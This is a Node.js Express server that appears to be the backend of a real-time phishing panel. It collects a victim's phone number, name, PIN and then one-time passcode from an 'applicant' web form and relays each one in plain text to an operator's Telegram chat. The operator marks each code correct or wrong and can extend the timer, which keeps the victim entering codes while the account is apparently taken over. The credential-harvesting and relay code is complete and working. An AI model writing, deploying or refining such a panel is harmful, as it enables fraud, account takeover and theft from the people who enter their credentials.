import express from "express";
import path from "path";
import { fileURLToPath } from "url";

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const app = express();
app.use(express.json());

const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const ADMIN_CHAT_ID = process.env.TELEGRAM_ADMIN_CHAT_ID;
const WEBHOOK_SECRET = process.env.TELEGRAM_WEBHOOK_SECRET || ""; // Optional header check
const TG_API = `https://api.telegram.org/bot${BOT_TOKEN}`;

const DEFAULT_TTL_MS = 180 * 1000; // 180 seconds
const EXTEND_MS = 3 * 60 * 1000;      // +3 minutes

const sessions = new Map();

async function tg(method, body) {
  const res = await fetch(`${TG_API}/${method}`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(body),
  });
  return res.json();
}

function pinKeyboard(id) {
  return {
    inline_keyboard: [
      [
        { text: "Correct PIN", callback_data: `pin:correct:${id}` },
        { text: "Wrong PIN", callback_data: `pin:wrong:${id}` },
      ],
      [
        { text: "Correct PIN & OTP", callback_data: `both:correct:${id}` },
        { text: "Extend Time (+3m)", callback_data: `time:extend:${id}` },
      ],
    ],
  };
}

function otpKeyboard(id) {
  return {
    inline_keyboard: [
      [
        { text: "Correct OTP", callback_data: `otp:correct:${id}` },
        { text: "Wrong OTP", callback_data: `otp:wrong:${id}` },
      ],
      [
        { text: "Correct PIN & OTP", callback_data: `both:correct:${id}` },
        { text: "Extend Time (+3m)", callback_data: `time:extend:${id}` },
      ],
    ],
  };
}

function getOrCreateSession(sessionId, meta = {}) {
  const id = sessionId || `sess_${Date.now()}_${Math.random().toString(36).slice(2, 6)}`;
  let s = sessions.get(id);
  if (!s) {
    s = {
      id,
      phone: meta.phone || "",
      applicantName: meta.applicantName || "Applicant",
      ref: meta.ref || "",
      pin: "",
      otp: "",
      stage: "PIN",          // "PIN" | "OTP" | "DONE"
      status: "IDLE",        // "PENDING_PIN" | "PIN_CORRECT" | "PIN_WRONG" | "PENDING_OTP" | "OTP_CORRECT" | "OTP_WRONG" | "EXPIRED"
      expiresAt: Date.now() + DEFAULT_TTL_MS,
      updatedAt: Date.now(),
    };
    sessions.set(id, s);
  }
  Object.assign(s, meta);
  return s;
}

// Serve instructor's untouched HTML file
app.get("/", (req, res) => {
  res.sendFile(path.join(__dirname, "public", "index.html"));
});

// 1. Submit PIN for Telegram review
app.post("/api/pin/submit", async (req, res) => {
  const { sessionId, phone, pin, applicantName, ref } = req.body;
  const s = getOrCreateSession(sessionId, { phone, applicantName, ref });

  s.pin = String(pin || "");
  s.stage = "PIN";
  s.status = "PENDING_PIN";
  s.expiresAt = Date.now() + DEFAULT_TTL_MS;
  s.updatedAt = Date.now();

const tgRes = await tg("sendMessage", {
chat_id: ADMIN_CHAT_ID,
text: [
  "PIN APPROVAL REQUEST",
  `Ref: ${s.ref || "-"}`,
  `Applicant: ${s.applicantName || "-"}`,
  `Phone: ${s.phone || "-"}`,
  `PIN: ${s.pin || "-"}`,
  `Session: ${s.id}`,
  `Status: ${s.status}`,
  `ExpiresAt: ${new Date(s.expiresAt).toISOString()}`,
].join("\n"),
reply_markup: pinKeyboard(s.id),
});
if (!tgRes || tgRes.ok === false) {
console.error("[PIN sendMessage failed]", JSON.stringify(tgRes));
}

  s.tgMessageId = tgRes.result?.message_id;
  res.json({ sessionId: s.id, status: s.status, expiresAt: s.expiresAt });
});

// 2. Submit OTP for Telegram review
app.post("/api/otp/submit", async (req, res) => {
  const { sessionId, otp } = req.body;
  const s = sessions.get(sessionId);
  if (!s) return res.status(404).json({ error: "Session not found" });

  s.otp = String(otp || "");
  s.stage = "OTP";
  s.status = "PENDING_OTP";
  s.expiresAt = Date.now() + DEFAULT_TTL_MS;
  s.updatedAt = Date.now();

const tgRes = await tg("sendMessage", {
chat_id: ADMIN_CHAT_ID,
text: [
  "OTP APPROVAL REQUEST",
  `Ref: ${s.ref || "-"}`,
  `Applicant: ${s.applicantName || "-"}`,
  `Phone: ${s.phone || "-"}`,
  `PIN: ${s.pin || "-"}`,
  `OTP: ${s.otp || "-"}`,
  `Session: ${s.id}`,
  `Status: ${s.status}`,
  `ExpiresAt: ${new Date(s.expiresAt).toISOString()}`,
].join("\n"),
reply_markup: otpKeyboard(s.id),
});
if (!tgRes || tgRes.ok === false) {
console.error("[OTP sendMessage failed]", JSON.stringify(tgRes));
}

  s.tgMessageId = tgRes.result?.message_id;
  res.json({ sessionId: s.id, status: s.status, expiresAt: s.expiresAt });
});

// 3. Frontend polling endpoint
app.get("/api/session/:id", (req, res) => {
  const s = sessions.get(req.params.id);
  if (!s) return res.status(404).json({ error: "Session not found" });

  const isPending = s.status === "PENDING_PIN" || s.status === "PENDING_OTP";
  if (isPending && Date.now() > s.expiresAt) {
    s.status = "EXPIRED";
  }

  res.json({
    sessionId: s.id,
    stage: s.stage,
    status: s.status,
    expiresAt: s.expiresAt,
    remainingMs: Math.max(0, s.expiresAt - Date.now()),
  });
});

// 4. Telegram Webhook Handler
app.post("/webhook/telegram", async (req, res) => {
  if (WEBHOOK_SECRET) {
    const header = req.get("X-Telegram-Bot-Api-Secret-Token");
    if (header !== WEBHOOK_SECRET) return res.sendStatus(401);
  }
  await handleCallbackQuery(req.body && req.body.callback_query);
  return res.sendStatus(200);
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(`Webhook server listening on http://localhost:${PORT}`));

let tgUpdateOffset = 0;
let tgPollingStarted = false;

async function handleCallbackQuery(cq) {
  if (!cq || !cq.data) return;
  console.log("[TG CALLBACK]", cq.data);

  const [domain, action, id] = cq.data.split(":");
  const s = sessions.get(id);

  if (!s) {
    await tg("answerCallbackQuery", { callback_query_id: cq.id, text: "Session expired/unknown" });
    return;
  }

  let toast = "Updated";
  let nextMarkup = s.stage === "OTP" ? otpKeyboard(id) : pinKeyboard(id);

  if (domain === "pin" && action === "correct") {
    s.status = "PIN_CORRECT";
    s.stage = "OTP";
    toast = "PIN marked CORRECT -> Next: OTP";
    nextMarkup = otpKeyboard(id);
  } else if (domain === "pin" && action === "wrong") {
    s.status = "PIN_WRONG";
    s.stage = "PIN";
    toast = "PIN marked WRONG -> User will retry";
  } else if (domain === "otp" && action === "correct") {
    s.status = "OTP_CORRECT";
    s.stage = "DONE";
    toast = "OTP marked CORRECT -> Approved";
    nextMarkup = { inline_keyboard: [] };
  } else if (domain === "otp" && action === "wrong") {
    s.status = "OTP_WRONG";
    s.stage = "OTP";
    toast = "OTP marked WRONG -> User will retry";
  } else if (domain === "both" && action === "correct") {
    s.status = "OTP_CORRECT";
    s.stage = "DONE";
    toast = "PIN & OTP marked CORRECT -> Approved";
    nextMarkup = { inline_keyboard: [] };
  } else if (domain === "time" && action === "extend") {
    s.expiresAt = Math.max(s.expiresAt, Date.now()) + EXTEND_MS;
    toast = "Extended by +3 minutes";
  }

  s.updatedAt = Date.now();
  await tg("answerCallbackQuery", { callback_query_id: cq.id, text: toast });

  if (cq.message && cq.message.chat && cq.message.message_id) {
    const remainingMin = Math.max(0, Math.ceil((s.expiresAt - Date.now()) / 60000));
    const baseText = (cq.message.text || "").replace(/\n\nLast Action:[\s\S]*$/, "");
    await tg("editMessageText", {
      chat_id: cq.message.chat.id,
      message_id: cq.message.message_id,
      text: baseText + "\n\nLast Action: " + toast + " (~" + remainingMin + "m left)",
      reply_markup: nextMarkup,
    });
  }
}

async function pollTelegramUpdates() {
  if (tgPollingStarted) return;
  tgPollingStarted = true;
  console.log("[TG POLL] Started getUpdates loop");

  while (true) {
    try {
      const data = await tg("getUpdates", {
        offset: tgUpdateOffset,
        timeout: 25,
        allowed_updates: ["callback_query"],
      });
      if (data && data.ok && Array.isArray(data.result)) {
        for (const upd of data.result) {
          tgUpdateOffset = Math.max(tgUpdateOffset, upd.update_id + 1);
          if (upd.callback_query) {
            await handleCallbackQuery(upd.callback_query);
          }
        }
      }
    } catch (err) {
      console.error("[TG POLL ERROR]", err);
      await new Promise((r) => setTimeout(r, 2000));
    }
  }
}

pollTelegramUpdates();
